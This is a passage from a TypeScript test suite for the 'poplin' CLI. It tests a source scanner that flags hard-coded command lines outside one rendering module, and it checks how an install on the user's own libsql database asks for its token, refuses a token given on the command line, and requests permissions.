   * the CLI reads a line, whitespace made one space, so a command that goes on over a line break is one.
   */
  const SPELLING = spellingOf(`@(?:${FILLED}|[\\w.-]+)+|${FILLED}`);

  /** The one line that reads like a command and is none, by its whole text, trimmed: the name the install gives its token at the provider. */
  const NAMED_LIKE_ONE = 'const TOKEN_NAME = "poplin install";';

  /** A piece of a literal as its string reads: a whole string, or a template's text between two of its expressions, with the line it begins on. */
  interface Piece {
    readonly line: number;
    readonly text: string;
  }

  /** A string or a whole template of the source as its string reads: one piece, or a template's pieces, an expression between each two. */
  type Literal = readonly Piece[];

  /** The line an offset of a text is on, counted from one. */
  function lineOf(text: string, offset: number): number {
    return text.slice(0, offset).split("\n").length;
  }

  /** The text of a literal, its pieces joined by the placeholder, one for each expression. */
  function textOf(literal: Literal): string {
    return literal.map((piece) => piece.text).join(FILLED);
  }

  /** The line an offset of a literal's text is reported on: the line the piece it falls in begins on; a line break inside the piece, the file's own or an escape's, moves nothing. */
  function lineIn(literal: Literal, offset: number): number {
    let from = 0;
    for (const piece of literal) {
      if (offset <= from + piece.text.length) return piece.line;

      from += piece.text.length + FILLED.length;
    }

    return literal.at(-1)?.line ?? 1;
  }

  /** The text with the characters from `start` to `end` made spaces, its line breaks kept, so every offset stays. */
  function blanked(text: string, start: number, end: number): string {
    return `${text.slice(0, start)}${text.slice(start, end).replace(/[^\n]/g, " ")}${text.slice(end)}`;
  }

  /** The tokens that are no text outside: the comments, and the strings and templates, which are read as literals. */
  const BLANKED: ReadonlySet<SyntaxKind> = new Set([
    SyntaxKind.SingleLineCommentTrivia,
    SyntaxKind.MultiLineCommentTrivia,
    SyntaxKind.StringLiteral,
    SyntaxKind.NoSubstitutionTemplateLiteral,
    SyntaxKind.TemplateHead,
    SyntaxKind.TemplateMiddle,
    SyntaxKind.TemplateTail,
  ]);

  /**
   * The source read by the scanner: the text outside its strings and templates, with every comment and every literal blanked, each character a space, so what remains keeps its offsets; and each literal as its string
   * reads it, decoded by the scanner, a template's expressions each a placeholder, a string inside such an expression its own. The scanner is read on through a template's expressions, so a closing brace that ends one
   * goes on with the template; it decides nothing else, so a `/` means nothing here, and a regular expression is text outside.
   */
  function scanSource(source: string): { readonly outside: string; readonly literals: readonly Literal[] } {
    const scanner = createScanner(false, undefined, source);
    const braces: ("template" | "block")[] = [];
    const open: Piece[][] = [];
    const literals: Literal[] = [];
    let outside = source;
    for (let kind = scanner.scan(); kind !== SyntaxKind.EndOfFile; kind = scanner.scan()) {
      kind = throughTemplates(scanner, kind, braces);
      const [start, end] = [scanner.getTokenStart(), scanner.getTokenEnd()];
      if (end === start) throw new Error(`no token at offset ${start}: ${JSON.stringify(source.slice(start, start + 40))}`);

      if (!BLANKED.has(kind)) continue;

      outside = blanked(outside, start, end);
      literals.push(...literalOf(kind, { line: lineOf(source, start), text: scanner.getTokenValue() }, open));
    }

    return { outside, literals };
  }

  /**
   * The literal a token completes: a string or a template without expressions, whole in one token; a template with them, opened at its head, grown at each middle, and completed at its tail, the innermost of
   * the templates open where one sits in another's expression; a comment completes none.
   */
  function literalOf(kind: SyntaxKind, piece: Piece, open: Piece[][]): Literal[] {
    if (kind === SyntaxKind.StringLiteral || kind === SyntaxKind.NoSubstitutionTemplateLiteral) return [[piece]];

    if (kind === SyntaxKind.TemplateHead) open.push([piece]);

    if (kind === SyntaxKind.TemplateMiddle) open.at(-1)?.push(piece);

    return kind === SyntaxKind.TemplateTail ? [[...(open.pop() ?? []), piece]] : [];
  }

  /** The kind a token is once read through the templates: a closing brace that ends a template's expression goes on with the template; the braces a token opens are kept, a template's and a block's apart. */
  function throughTemplates(scanner: ReturnType<typeof createScanner>, scanned: SyntaxKind, braces: ("template" | "block")[]): SyntaxKind {
    const kind = scanned === SyntaxKind.CloseBraceToken && braces.pop() === "template" ? scanner.reScanTemplateToken(false) : scanned;
    if (kind === SyntaxKind.TemplateHead || kind === SyntaxKind.TemplateMiddle) braces.push("template");
    if (kind === SyntaxKind.OpenBraceToken) braces.push("block");

    return kind;
  }

  /** The files that write one: the one module that renders every command the install family prints, the help pages, whose usage lines are patterns and not steps, and the Worker's own answers, which know no line. */
  const WRITES_COMMANDS = new Set([
    "packages/cli/src/install/line/command.ts",
    "packages/cli/src/install/first/help.ts",
    "packages/cli/src/install/remove/help.ts",
    "packages/cli/src/install/repair/help.ts",
    "packages/providers/cloudflare/src/shared/worker/worker.ts",
  ]);

  /** How far after the program's name a command's words are read in the text outside the literals, a regular expression's; inside a literal, they are read to its end. */
  const CANDIDATE = 400;

  /**
   * The lines of a text that write a command line, by the guards' one rule: each spelling of the program with what follows it, so far.
   *
   * @param lineAt - the file's line an offset of the text is reported on
   */
  function commandLinesIn(text: string, lineAt: (offset: number) => number, bound: number): number[] {
    return [...text.matchAll(SPELLING)].flatMap((match) => (commandLineAt(text, match, bound) ? [lineAt(match.index)] : []));
  }

  /** The lines of a source that write a command line, each with its place in the file, comments aside, but for the one line allowed by its text: the text outside the literals read so far, each literal read whole. */
  function commandLinesOf(source: string, file: string): string[] {
    const { outside, literals } = scanSource(source);
    const lines = source.split("\n");
    const found = new Set([
      ...commandLinesIn(outside, (offset) => lineOf(outside, offset), CANDIDATE),
      ...literals.flatMap((literal) => commandLinesIn(textOf(literal), (offset) => lineIn(literal, offset), Number.POSITIVE_INFINITY)),
    ]);

    return [...found]
      .sort((a, b) => a - b)
      .map((at) => [at, lines[at - 1]?.trim() ?? ""] as const)
      .filter(([, line]) => line !== NAMED_LIKE_ONE)
      .map(([at, line]) => `${file}:${at}: ${line}`);
  }

  /** A publish line longer than the text outside a literal is read for: a long server and a long title before the path, which a literal is read through to. */
  const LONG_PUBLISH = `const fix = "poplin --server https://${"h".repeat(200)}.example.com --title '${"t".repeat(200)}' ./dist";`;

  // Control: the guard, exemptions included, must catch a command wherever it sits in the text, a string, a template, a regular expression, after any expression, and a publish by its path alone;
  // and pass a comment, the token's name, a sentence that names the program, and a version after it.
  test("the guard finds a command line wherever it sits in the text, comments aside, and passes the token's name and a sentence that names the program", () => {
    const caught = [
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, which builds a command by a template
      "const fix = `poplin ${work} --dry-run`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, which builds a command by a template
      "const fix = `poplin ${step} ${provider.id}`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, which builds a command by a template
      "return `poplin install ${provider.id}`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, which builds a command by a template
      "const fix = `(poplin ${step})`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, which builds a command by a template
      "const fix = `poplin@latest ${step}`;",
      'const fix = "poplin publish .";',
      'const fix = "poplin\\x20install foo";',
      'const fix = "npx poplin install foo";',
      'const ratio = config.default / 2; const fix = "poplin install foo";',
      'const ratio = type / 2; const fix = "poplin install foo";',
      'const ratio = count! / 2; const fix = "poplin install foo";',
      'const ratio = obj.if(x) / 2; const fix = "poplin install foo";',
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, which builds a command by a template
      "const fix = `poplin@${version} install foo`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a template whose expression holds another
      "const fix = `poplin ${x ? `--place ${p}` : \"\"} install foo`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a command right after an expression
      "const fix = `${indent}poplin install foo`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a command built by a template after an expression
      "const fix = `${indent}poplin ${step}`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a command built by a template with two spaces
      "const fix = `poplin  ${step}`;",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a version filled in whole by an expression
      "const fix = `poplin${latest ? \"@latest\" : \"\"} install foo`;",
      'if (ok) /\\w+/.exec(name)?.forEach(() => show("poplin install foo"));',
      'while (ok) /\\w+/.test(name) && show("poplin install foo");',
      'if (ok) { /\\w+/.exec(name)?.forEach(() => show("poplin install foo")); }',
      'if (ok) {} /\\w+/.test(x) && show("poplin install foo");',
      'for await (const x of xs) /\\w+/.exec(x)?.forEach(() => show("poplin install foo"));',
      'const fix = "poplin ./dist";',
      'const fix = "poplin .";',
      'const fix = "poplin ..";',
      'const fix = "poplin docs/dist";',
      'const fix = "poplin C:\\\\dist";',
      'const fix = "poplin C:";',
      'const fix = "poplin --dry-run install foo";',
      'const fix = "poplin --add-user you@example.com doctor --repair --no-domain";',
      'const fix = "poplin --site report ./dist";',
      'const fix = "poplin --server example.com login";',
      "const fix = \"poplin --title 'Team report' ./dist\";",
      "const fix = 'poplin --machine \"Office laptop\" login';",
      "const fix = \"poplin --title='Team report' ./dist\";",
      "const fix = `poplin --dry-run\ninstall foo`.replace(/\\s+/g, \" \");",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a command's name with an expression right after it
      "const fix = `poplin install${dry ? \" --dry-run\" : \"\"} foo`;",
      'const fix = "poplin ~";',
      'const fix = "poplin <folder>";',
      'const fix = "Publish by hand: npx poplin <folder>";',
      // The literal's own closing quote is no quote of the line: the string after it, of any kind, is another statement's, or another field's.
      'const fix = "poplin update";\nconst msg = "done";',
      "const fix = 'poplin install';\nconst msg = 'done';",
      'const fix = "poplin --server example.com login";\nconst msg = `done`;',
      'const row = { hint: "poplin list", label: "List" };',
      // An escape for whitespace spells the whitespace: a tab or a line break between the program and its command's word.
      'const fix = "poplin\\tinstall foo";',
      'const fix = "poplin\\ninstall foo";',
      'const fix = "npx\\tpoplin install foo";',
      'const fix = "npx\\tpoplin";',
      'const fix = "poplin\\rinstall foo";',
      'const fix = "poplin\\r\\ninstall foo";',
      'const fix = "poplin\\x09install foo";',
      'const fix = "poplin\\u000ainstall foo";',
      'const fix = "poplin\\u{0020}install foo";',
      LONG_PUBLISH,
      // A quote of the text around the command closes its words: the one that opened right before the program's name, or one right after the command's word, whichever quote the literal lets stand bare or escaped.
      'const said = "Run \\"poplin doctor\\" then \\"done\\"";',
      "const said = 'Run \"poplin doctor\" then \"done\"';",
      'const said = "Try \'poplin list\' or \'help\'";',
      "const said = 'Try \\'poplin list\\' or \\'help\\'';",
      'const said = "Then run poplin doctor\\", he said";',
      // A quoted value inside the command: its quotes are a span of the shell's, and the quote of the prose right after the command's word closes the command.
      `const said = ${JSON.stringify('Then run poplin --machine "Office laptop" login" then "ok"')};`,
      `const said = ${JSON.stringify('He said "run poplin --machine \'Office laptop\' login" then "done".')};`,
      'const fix = "run poplin install.";',
      'const fix = "poplin install?";',
      'const fix = "poplin list!";',
      'const fix = "[poplin list]";',
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a version expression that holds braces
      "const fix = `poplin${obj({ a: 1 })} install foo`;",
      // A regular expression that spells a command is a hit too: one in source is no command, and is allowed by its exact text, with its reason.
      "const re = /poplin install/;",
    ];
    const passed = [
      NAMED_LIKE_ONE,
      `${NAMED_LIKE_ONE}\nconst FORM_WORDS = { add: "Add more" };`,
      'const PROBE_BYTES = new TextEncoder().encode("poplin probe\\n");',
      'const words = "This build of poplin includes no provider";',
      'const ran = "poplin installs nothing twice";',
      'const release = "the poplin 0.1.0 release";',
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a version phrase as the family writes it now
      "const said = `${poplinOf(version)} is installed`;",
      "// Fix: npx poplin install foo",
      "/* run poplin install foo */ const x = 1;",
      "/**\n * then run poplin install foo\n */",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the snippet is source under test, a comment after a template's expression
      "const said = `${host}//path`; // npx poplin install foo",
      'const fix = "my-poplin install foo";',
    ];

    expect([caught.map((source) => commandLinesOf(source, "x.ts").length), passed.map((source) => commandLinesOf(source, "x.ts")), LONG_PUBLISH.length > CANDIDATE]).toEqual([caught.map(() => 1), passed.map(() => []), true]);
  });

  // Control: a hit is reported on the line its literal's piece begins on: an escape's line break moves it nowhere, and a template's expression over several lines is counted by the file, as the piece after it begins.
  test.each([
    ["an escaped line break before the command, in a template", "const msg = `prefix\\npoplin install cloudflare`;", 1],
    ["an escaped line break before the command, in a string", 'const msg = "prefix\\npoplin install cloudflare";', 1],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: the row is source under test, a template's expression over three lines
    ["an expression over three lines before the command", "const msg = `${\n  title\n}poplin install cloudflare`;", 3],
    ["a line break of the template before the command", "const msg = `first\nnpx poplin install cloudflare`;", 1],
    ["an escaped line break before the command, the exempt line next", "const tip = `Fix:\\npoplin doctor`;\nconst TOKEN_NAME = \"poplin install\";", 1],
  ])("the line reported for %s is the piece's own, and the exemption reads that line", (_name, source, line) => {
    expect(commandLinesOf(source, "x.ts").map((found) => found.slice("x.ts:".length))).toEqual([`${line}: ${source.split("\n")[line - 1]?.trim()}`]);
  });

  /** The shapes a leading option takes before the command's word: none, a switch, a value joined or apart, quoted with a space or an apostrophe, empty, or an expression a template fills in. */
  const LEADING = [
    "",
    "--json",
    "--server=example.com",
    "--server example.com",
    "--server 'Team report'",
    "--server 'Team'\\''s report'",
    '--server ""',
    "--server Team\\ report",
    '--server "Team \\"Blue\\" report"',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: the row is source under test, an expression a template fills in as the option's value
    "--server ${host}",
  ] as const;

  /** What follows the command's word: nothing, or an expression a template fills in. */
  // biome-ignore lint/suspicious/noTemplateCurlyInString: the row is source under test, an expression a template fills in after the command's word
  const AFTER = ["", " ${arg}"] as const;

  /** How a source writes the line: as one string of either quote or as a template with a line break between the words, each backslash and the literal's own quote escaped as the source must write them. */
  const LITERALS = {
    string: (line: string) => `const fix = "${line.replaceAll("\\", "\\\\").replaceAll('"', '\\"')}";`,
    single: (line: string) => `const fix = '${line.replaceAll("\\", "\\\\").replaceAll("'", "\\'")}';`,
    template: (line: string) => `const fix = \`${line.replaceAll("\\", "\\\\").replace(" ", "\n")}\`;`,
  } as const;

  /** What the source writes after the statement: nothing, or another statement with a literal of each kind, whose opening quote the reader must not pair with the command's closing one. */
  const THEN = ["", '\nconst msg = "done";', "\nconst msg = 'done';", "\nconst msg = `done`;"] as const;

  // Control: every command of the table, after every leading option a line may carry, with an expression after it or not, in a string of either quote and in a template over a line break, followed by nothing or by
  // another literal of each kind, is caught once: one reader for them all.
  test("the guard finds every command of the table behind every leading option, in a string and in a template over a line break, before another literal or none", () => {
    const names = [...new Set([...COMMANDS, ...PROVIDER_COMMANDS].map((command) => command.name))];
    const cells = fastCartesian([names, LEADING, AFTER, Object.keys(LITERALS) as (keyof typeof LITERALS)[], THEN]);
    const missed = cells.filter(([name, leading, after, literal, then]) => commandLinesOf(`${LITERALS[literal](`poplin ${leading === "" ? "" : `${leading} `}${name}${after}`)}${then}`, "x.ts").length !== 1);

    expect([cells.length > 1_000, missed]).toEqual([true, []]);
  });

  // Drift: four producers wrote a command of their own, the parsers' fixes and the missing-provider stops among them, and each dropped a choice of the line, the dry run or the data kept. A literal outside the one module is one.
  test("no file of the install family or of the provider writes a command line of poplin's but the one module, the help pages, and the Worker's answers: every printed command is that module's rendering of the line", async () => {
    const found: string[] = [];
    for (const pattern of ["packages/cli/src/install/**/*.ts", "packages/providers/cloudflare/src/**/*.ts"]) {
      for await (const file of sources(pattern)) {
        if (!WRITES_COMMANDS.has(file)) found.push(...commandLinesOf(readFileSync(join(ROOT, file), "utf8"), file));
      }
    }

    expect(found).toEqual([]);
  });

  test("every call of the one function that words a place is listed by its file, so that a new emitter is read for the place it is given", async () => {
    const found: Record<string, number> = {};
    for (const [pattern, call] of [["packages/cli/src/**/*.ts", EMITTER_CALL.cli], ["packages/providers/*/src/**/*.ts", EMITTER_CALL.provider]] as const) {
      for await (const file of sources(pattern)) {
        const lines = readFileSync(join(ROOT, file), "utf8").split("\n").filter((line) => !COMMENT_LINE.test(line) && !line.includes("function ") && call.test(line)).length;
        if (lines > 0) found[file] = lines;
      }
    }

    expect(found).toEqual(EMITTERS);
  });
});

describe("an install whose records are in a database of the person's own", () => {
  /** The database the install names, and its token, made up. */
  const OWN_DATABASE = { url: "https://my-database-example.turso.io" } as const;
  const TOKEN_GIVEN = "example-database-token";

  /** The Worker's variable of that database, in place of the D1 binding; and the token's secret. */
  const RECORDS = { name: "DATABASE", type: "json", json: OWN_DATABASE };
  const TOKEN_SECRET = { name: "DATABASE_TOKEN", type: "secret_text" };

  /** The marks of a Worker on that database: every mark but the D1 binding, with the variable. */
  const OWN_MARKS = [...MARKS.filter((mark) => mark.name !== "DB"), RECORDS];

  /** The place under the domain with its records in that database, as an install's line names it, with the token and without. */
  const OWN_DB: Where = { ...DOMAIN, database: { kind: "libsql", database: OWN_DATABASE }, databaseToken: { value: TOKEN_GIVEN, from: "variable" } };
  const OWN_DB_UNTOKENED: Where = { ...OWN_DB, databaseToken: undefined };

  /** The token's variable as a repair's or a removal's read holds it, of no token's shape: checked at the look alone, where the records are read with it. */
  const STRAY: Where["databaseToken"] = { value: "two words", from: "variable" };

  /** The words of the place with its records in that database, every option of an install's line written. */
  const OWN_DB_LINE = `--domain example.com --storage r2 --database libsql --database-url ${OWN_DATABASE.url}`;

  /** The bucket of the person's own, as the Worker's variable names it. */
  const OWN_STORAGE = { name: "STORAGE", type: "json", json: { ...OWN_NAMED, direct_uploads: false } };

  // Drift: a started install goes on where its Worker says its records are; one named for another database, or for the database poplin makes, would write its first settings into the wrong one.
  test.each([
    ["for that database, named for the database poplin makes", OWN_MARKS, DOMAIN, `This account has an incomplete install whose records are in my-database-example.turso.io. Pass ${OWN_DB_LINE}.`],
    ["for the database poplin makes, named for that database", MARKS, OWN_DB, "This account has an incomplete install whose records are in the database poplin made. Pass --domain example.com --storage r2 --database d1."],
  ])("finds an install that was started %s, and refuses the place with the line that goes on", async (_name, marks, where, words) => {
    const looked = await found(fresh({ noWorker: false, bindings: [...marks, STARTED_FOR.domain] }), where);
    const same = await found(fresh({ noWorker: false, bindings: [...OWN_MARKS, STARTED_FOR.domain] }), OWN_DB);

    expect([looked.shown, same.shown]).toMatchObject([{ state: "refused", why: "other_place", words }, { state: "started", where: { database: { kind: "libsql", database: OWN_DATABASE }, databaseToken: undefined } }]);
  });

  // Drift: a Worker whose DATABASE names no database the install can use, or that binds both databases, holds every run: a repair would mend the wrong install, and an install would go on beside it.
  test.each([
    [
      "a DATABASE variable the install cannot read",
      [...OWN_MARKS.filter((mark) => mark.name !== "DATABASE"), { name: "DATABASE", type: "json", json: { url: "http://localhost:8080" } }],
      "This account's Worker has a DATABASE variable that names no database this install can use: set it right on the Worker's Settings page, or install again (bad-url)",
    ],
    ["both databases bound", [...MARKS, RECORDS], "This account's Worker binds both DB, the database poplin made, and DATABASE, a database of your own: remove one on the Worker's Bindings page, then rerun"],
  ])("holds every run at a Worker with %s, in one line", async (_name, bindings, words) => {
    const looked = await found(fresh({ noWorker: false, bindings: [...bindings, UNDER_DOMAIN, IN_ACCOUNT] }), DOMAIN, TOKEN, "repair");

    expect(looked.shown).toMatchObject({ state: "held", words, after: "again" });
  });

  // Drift: the records are read with the database's token, which the Worker holds as a secret nobody reads back: the look of a repair asks for it, by the one hidden question, and a removal's only where it reads the records.
  test("asks a repair of a whole install for the token where the line gave none, or the variable holds a text of no token's shape, a removal only where the files are in a bucket of the person's own, and an install at a whole Worker alone", async () => {
    const whole = [...OWN_MARKS, UNDER_DOMAIN, IN_ACCOUNT, TOKEN_SECRET];
    // The question is the provider's own, hung on the look: the look is run as the provider runs it.
    const look = async (bindings: readonly Record<string, unknown>[], where: Where, work: Rights["work"]): Promise<Found<Where, Place>> => {
      const world = await worldOf(fresh({ noWorker: false, bindings: [...bindings] }));

      return installer.find(TOKEN as Token, where, world.reach, work);
    };
    const ask = async (bindings: readonly Record<string, unknown>[], where: Where, work: Rights["work"]): Promise<string> => {
      const looked = await look(bindings, where, work);

      return looked.state === "choice" ? `${looked.question.key}: ${looked.question.give}` : looked.state;
    };
    const asked = await look(whole, OWN_DB_UNTOKENED, "repair");
    const answered = asked.state === "choice" ? asked.question.answer(TOKEN_GIVEN) : undefined;
    // A whole Worker at another place than the line named is told as whole, where it is, with no question: the work's own check says where the install is, and reads no record here. The removal's case
    // is the one that asks at the same place, files in a bucket of the person's own beside the database.
    const elsewhere = installer.read({ flags: new Map([["no-domain", true]]), env: {}, work: "repair" });
    const ownStored = [...whole.filter((mark) => mark.name !== "SITES"), OWN_STORAGE];
    const away = elsewhere.ok ? [await ask(whole, elsewhere.where, "repair"), await ask(ownStored, elsewhere.where, "remove"), await ask(whole, elsewhere.where, "install")] : elsewhere;
    // The install's line naming no database keeps the variable's token through the read, unchecked, for the look to check at a whole Worker on the person's database.
    const bare = installer.read({ flags: new Map([["domain", "example.com"]]), env: { POPLIN_DATABASE_TOKEN: TOKEN_GIVEN }, work: "install" });
    const kept = bare.ok ? await look(whole, bare.where, "install") : bare;

    expect([
      await ask(whole, OWN_DB_UNTOKENED, "repair"),
      await ask(whole, OWN_DB, "repair"),
      await ask(whole, OWN_DB_UNTOKENED, "remove"),
      await ask([...whole.filter((mark) => mark.name !== "SITES"), OWN_STORAGE], OWN_DB_UNTOKENED, "remove"),
      await ask([...MARKS, UNDER_DOMAIN, IN_ACCOUNT], OWN_DB_UNTOKENED, "repair"),
      await ask([...OWN_MARKS, STARTED_FOR.domain], OWN_DB_UNTOKENED, "repair"),
      await ask([...OWN_MARKS.filter((mark) => mark.name !== "SITES"), OWN_STORAGE, STARTED_FOR.domain], { ...OWN_DB_UNTOKENED, storage: { kind: "s3", bucket: OWN_NAMED } }, "remove"),
      // An install at a whole Worker: the command's check reads the records, as a repair does; at a started one the install asks for the token itself, and on the database poplin made nothing asks.
      await ask(whole, OWN_DB_UNTOKENED, "install"),
      await ask(whole, OWN_DB, "install"),
      await ask([...OWN_MARKS, STARTED_FOR.domain], OWN_DB_UNTOKENED, "install"),
      await ask([...MARKS, UNDER_DOMAIN, IN_ACCOUNT], DOMAIN, "install"),
      // A variable of no token's shape is asked for anew, with what it holds said, where the records are read with it; one beside a Worker on D1 is read at no point.
      await ask(whole, { ...OWN_DB, databaseToken: STRAY }, "repair"),
      await ask([...MARKS, UNDER_DOMAIN, IN_ACCOUNT], { ...DOMAIN, databaseToken: STRAY }, "repair"),
    ]).toEqual([
      "database_token: set POPLIN_DATABASE_TOKEN",
      "whole",
      "whole",
      "database_token: set POPLIN_DATABASE_TOKEN",
      "whole",
      "started",
      "database_token: set POPLIN_DATABASE_TOKEN",
      "database_token: set POPLIN_DATABASE_TOKEN",
      "whole",
      "started",
      "whole",
      "database_token: set POPLIN_DATABASE_TOKEN to the token: it holds a space or a character a token cannot",
      "whole",
    ]);
    expect(answered?.ok ? answered.where.databaseToken : answered).toEqual({ value: TOKEN_GIVEN, from: "line" });
    expect([bare.ok && bare.where.databaseToken, "state" in kept ? kept.state : kept, away]).toEqual([{ value: TOKEN_GIVEN, from: "variable" }, "whole", ["whole", "whole", "whole"]]);
  });

  // Drift: a repair's and a removal's line cannot name where the records are, so a form of theirs that dropped the D1 right would drop it for an install on the database poplin made; the install's line names it, and its form drops it.
  test("the token form of each command, from the place its own parser reads: the install's on a database of the person's own asks for no D1 right, and the repair's and the removal's ask for it", () => {
    const env = { POPLIN_DATABASE_TOKEN: TOKEN_GIVEN };
    const keys = (form: TokenForm): string[] => JSON.parse(decodeURIComponent(new URL(form.link).searchParams.get("permissionGroupKeys") ?? "[]")).map((right: { readonly key: string }) => right.key);
    const asked = (form: TokenForm): [boolean, boolean] => [form.summary.some((group) => group.rights.some((right) => right.name === "D1: Edit")), keys(form).includes("d1")];
    const install = placeIn(PARSERS.install(`npx poplin install cloudflare ${OWN_DB_LINE}`, env)) as Where;
    const repair = placeIn(PARSERS.repair("npx poplin doctor --repair --domain example.com", env)) as Where;
    const uninstall = placeIn(PARSERS.uninstall("npx poplin uninstall cloudflare --domain example.com", env)) as Where;

    expect([asked(installer.form(install, "install", "needed")), asked(installer.form(repair, "repair", "needed")), asked(installer.form(uninstall, "remove", "needed"))]).toEqual([[false, false], [true, true], [true, true]]);
  });

  // Drift: the token's option is refused on every line of the family, with the line that says what to set: a removal's line that took it, or refused it without the Fix line, would send a person to the help.
  test.each([
    ["install", "npx poplin install cloudflare --domain example.com --database-token example", "Fix: set POPLIN_DATABASE_TOKEN, or answer the question: a secret on the line lands in the shell's history"],
    ["repair", "npx poplin doctor --repair --domain example.com --database-token example", "Fix: set POPLIN_DATABASE_TOKEN, for a new token: a secret on the line lands in the shell's history"],
    ["uninstall", "npx poplin uninstall cloudflare --no-domain --database-token example", "Fix: set POPLIN_DATABASE_TOKEN, or answer the question: a secret on the line lands in the shell's history"],
  ] as const)("the %s line refuses --database-token with the line that names the variable", (command, line, fix) => {
    const parsed = PARSERS[command](line, {});

    expect(parsed.kind === "stop" && "lines" in parsed.stop ? parsed.stop.lines : parsed.kind).toEqual(["Unknown option --database-token", fix]);
  });

  // Drift: an install on a database of the person's own reads no D1 database: a token asked for no D1 right would otherwise be blocked by the look alone.
  test("the look of an install on such a database lists no D1 database, and is not blocked by a token that may not read D1", async () => {
    const world = await worldOf(fresh({ refuse: `GET /accounts/${ACCOUNT}/d1/database` }), ownDatabaseOf(OWN_DATABASE, TOKEN_GIVEN).meets);
    const looked = await installer.find(TOKEN as Token, OWN_DB, world.reach, "install");

    expect([looked.state, world.asked.filter((entry) => entry.path.includes("/d1/"))]).toEqual(["none", []]);
  });
});
